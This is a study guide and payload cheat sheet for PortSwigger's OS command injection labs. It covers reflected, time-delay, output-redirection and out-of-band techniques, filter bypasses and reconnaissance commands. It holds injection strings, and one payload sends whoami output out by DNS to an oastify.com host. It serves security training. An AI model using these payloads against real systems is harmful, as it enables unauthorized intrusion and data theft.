# OS Command Injection – PortSwigger Solutions & Payload Reference

## 1. Where to Test

OS command injection happens when an application passes user-controlled input to an operating system command without proper protection.

Look for features that process user input through system commands.

### Common Parameters to Test

| Parameter | Example |
|---|---|
| `productId` | `productId=1` |
| `storeId` | `storeId=1` |
| `email` | `email=user@example.com` |
| `filename` | `filename=report.pdf` |
| `host` | `host=example.com` |
| `ip` | `ip=127.0.0.1` |
| `domain` | `domain=example.com` |
| `file` | `file=document.txt` |
| `command` | `command=status` |
| `path` | `path=/images/logo.png` |

### Common Places to Inspect

1. Product availability checks.
2. Store or location selection.
3. Email functionality.
4. DNS lookup features.
5. Network diagnostic tools.
6. File processing functionality.
7. Image resizing or conversion.
8. Backup and export functionality.
9. Hostname or IP address lookup.
10. Features that interact with external system utilities.

**Burp Suite Tip:** Inspect GET parameters, POST parameters, JSON properties, and relevant HTTP headers. Pay attention to values that might be passed to system commands.

---

## 2. Core Command Separators

Command separators allow multiple commands to be included in one shell input.

### General Separators

| Separator | Behavior |
|---|---|
| `&` | Runs the following command without waiting for the previous command to succeed. |
| `&&` | Runs the second command only if the first succeeds. |
| `\|` | Sends the first command's output to the second command. |

### Linux / Unix Separators

| Separator | Behavior |
|---|---|
| `;` | Executes commands sequentially. |
| Newline | Separates commands. |
| `` `command` `` | Executes a command and inserts its output. |
| `$(command)` | Command substitution. |

### Important Differences

```bash
whoami ; pwd
```
Executes both commands.

```bash
whoami && pwd
```
Executes `pwd` only if `whoami` succeeds.

```bash
whoami || pwd
```
Executes `pwd` only if `whoami` fails.

```bash
whoami | pwd
```
Sends the output of `whoami` to `pwd` through a pipe.

```bash
echo $(whoami)
```
Executes `whoami` and displays its output through `echo`.

**Remember:** `|` and `||` have completely different meanings.

---

## 3. Visible Output Injection

### Lab 1: OS Command Injection, Simple Case

**Level:** Apprentice

**Technique:** Reflected command output.

**Parameters to test:**
- `productId`
- `storeId`

**Example payloads:**

```text
productId=1&storeId=1;whoami
```

```text
productId=1&storeId=1|whoami
```

**Explanation:**
- The application uses the supplied values when executing an operating system command.
- An injected command executes alongside the original command.
- If the output is reflected in the HTTP response, the executed command's result becomes visible.

**Key takeaway:** Start by identifying whether command output is returned directly in the response.

---

## 4. Blind OS Command Injection

Blind command injection occurs when commands execute successfully but their output is not displayed in the HTTP response.

There are three main techniques covered by these labs:

1. Time delay.
2. Output redirection.
3. Out-of-band interaction (OAST).

### Lab 2: Blind OS Command Injection with Time Delays

**Level:** Practitioner

**Technique:** Time-based detection.

**Example Linux payloads:**

```bash
; sleep 10 ;
```

```bash
| sleep 10
```

```bash
$(sleep 10)
```

**Example Windows payloads:**

```cmd
& ping -n 11 127.0.0.1 &
```

```cmd
& timeout /t 10 &
```

**Explanation:**
- The injected command introduces a delay.
- Observe the HTTP response time.
- If the response takes noticeably longer, it may indicate successful command execution.

**Important:**
- Linux commonly uses `sleep` for delays.
- Windows commonly uses `ping` or `timeout`.
- Asynchronous execution can make time-based detection unreliable.

### Lab 3: Blind OS Command Injection with Output Redirection

**Level:** Practitioner

**Technique:** Output redirection.

**Example payload from the lab:**

```text
' & whoami > /var/www/images/whoami.txt "
```

**Explanation:**
- `whoami` retrieves the current system user.
- `>` redirects command output into a file.
- `/var/www/images/` is the writable directory used in this lab.
- The resulting file can be accessed through the application's web server.

**Important concepts:**

| Symbol | Meaning |
|---|---|
| `>` | Redirects output into a file, replacing existing content. |
| `>>` | Appends output to an existing file. |
| `/var/www/images/` | Web-accessible directory used in this lab. |

**Key takeaway:** Blind execution does not necessarily mean output cannot be retrieved. Output redirection can make it accessible through a web-accessible location.

### Lab 4: Blind OS Command Injection with Out-of-Band Interaction

**Level:** Practitioner

**Technique:** OAST.

**Tool:** Burp Collaborator.

**Example payload:**

```bash
`nslookup UNIQUE-ID.oastify.com`
```

**Explanation:**
- `nslookup` performs a DNS lookup.
- The unique Collaborator domain identifies the interaction.
- Burp Collaborator monitors incoming DNS requests.
- A received interaction indicates that the application executed the command and made an external DNS request.

**Important:** This technique is useful when:
- Command output is not reflected.
- A writable web directory is unavailable.
- Commands execute asynchronously.

### Lab 5: Blind OS Command Injection with Out-of-Band Data Exfiltration

**Level:** Practitioner

**Technique:** OAST-based data retrieval.

**Example payload:**

```bash
$(nslookup `whoami`.UNIQUE-ID.oastify.com)
```

**Explanation:**
- The command substitution executes another command.
- Its output becomes part of the DNS lookup.
- Burp Collaborator records the resulting DNS interaction.
- The unique subdomain can reveal information about the executed command.

**Key takeaway:** OAST can confirm command execution and, in authorized labs, demonstrate that command output can be transmitted through an external interaction.

---

## 5. Filter Bypass Concepts

Applications sometimes block certain characters or words. However, simple filtering does not guarantee that shell input is safe.

### A. Space Filtering

**Concept:** Some shell syntax can represent whitespace without using a literal space.

Common examples to recognize:

```bash
${IFS}
$IFS
```

**Explanation:**
- `IFS` stands for Internal Field Separator.
- It normally contains whitespace characters such as spaces and tabs.
- Shell expansion can change how input is interpreted.

### B. Keyword Filtering

**Concept:** Some filters block specific command names instead of preventing shell execution.

**Explanation:**
- Filtering a few command names is not a reliable security control.
- Different shell parsing and expansion behavior can produce unexpected results.

### C. Slash Filtering

**Concept:** Some filters attempt to block `/` to prevent access to absolute paths.

**Explanation:**
- Shell variables and expansion mechanisms can affect how paths are interpreted.
- Blocking one character does not replace proper input validation.

### D. Newline and Tab Handling

| Encoding | Meaning |
|---|---|
| `%0a` | Newline |
| `%09` | Tab |
| `%20` | Space |
| `%26` | `&` |
| `%3b` | `;` |
| `%7c` | `\|` |

**Explanation:**
- These are URL-encoded representations of characters.
- Applications may decode them before processing input.
- Always understand how many decoding stages occur.

---

## 6. PortSwigger Lab Mapping

| Lab | Level | Technique |
|---|---|---|
| CINJ.01 – OS command injection, simple case | Apprentice | Reflected output |
| CINJ.02 – Blind OS command injection with time delays | Practitioner | Time-based detection |
| CINJ.03 – Blind OS command injection with output redirection | Practitioner | Output redirection |
| CINJ.04 – Blind OS command injection with out-of-band interaction | Practitioner | OAST interaction |
| CINJ.05 – Blind OS command injection with out-of-band data exfiltration | Practitioner | OAST data retrieval |

---

## 7. Initial Information Gathering

Once command execution has been confirmed in an authorized lab, these commands help identify the environment.

| Purpose | Linux | Windows |
|---|---|---|
| Current user | `whoami` | `whoami` |
| User information | `id` | `whoami /all` |
| Operating system | `uname -a` | `ver` |
| Network configuration | `ip a` | `ipconfig` |
| Running processes | `ps -ef` | `tasklist` |
| Current directory | `pwd` | `cd` |

---

## 8. Detection Checklist

Use this checklist when testing each potentially vulnerable input in an authorized environment.

- [ ] Identify parameters that may reach operating system commands.
- [ ] Inspect GET and POST parameters.
- [ ] Inspect JSON request properties.
- [ ] Check whether command output appears in the response.
- [ ] Determine whether the application uses Linux or Windows.
- [ ] Understand the shell context and existing command structure.
- [ ] Check whether execution is synchronous or asynchronous.
- [ ] Identify whether output is reflected or hidden.
- [ ] Understand whether the application performs URL decoding.
- [ ] Record the vulnerable parameter and evidence.

### Choosing the Detection Method

| Observation | Relevant technique |
|---|---|
| Output appears in HTTP response | Reflected output |
| Output is hidden, response is delayed | Time-based detection |
| Server has a writable web directory | Output redirection |
| Execution is blind and asynchronous | OAST interaction |
| External interaction contains command output | OAST data retrieval |

---

## 9. Common Mistakes

**1. Confusing `|` with `||`**

- `|` is a pipe.
- `||` is a conditional OR operator.

**2. Assuming every command produces visible output**

Blind command injection may execute successfully without returning command output.

**3. Relying only on time delays**

Asynchronous execution can prevent delays from appearing in the HTTP response.

**4. Confusing URL encoding with command execution**

URL encoding changes how characters are represented. It does not automatically execute commands.

**5. Assuming Linux and Windows behave identically**

Different operating systems and shells support different commands and syntax.

**6. Assuming a blocked character means the application is secure**

Filtering individual characters is not a reliable way to prevent command injection.

---

## 10. Final Key Takeaways

| Concept | Remember |
|---|---|
| Command separators | Allow multiple commands to be processed. |
| Reflected output | Command results appear in the HTTP response. |
| Blind injection | Commands execute without visible output. |
| Time delay | Helps detect hidden command execution. |
| Output redirection | Sends output into a file. |
| OAST | Detects external DNS or HTTP interactions. |
| Data exfiltration | Demonstrates that command output can leave the application. |
| Filter bypass | Simple character blacklists are unreliable. |

**Main Lesson:** OS command injection occurs when an application passes untrusted user input into an operating system command without safely separating data from executable instructions.

**Recommended Tools:**
- Burp Suite Repeater
- Burp Suite Intruder
- Burp Collaborator
- Browser Developer Tools
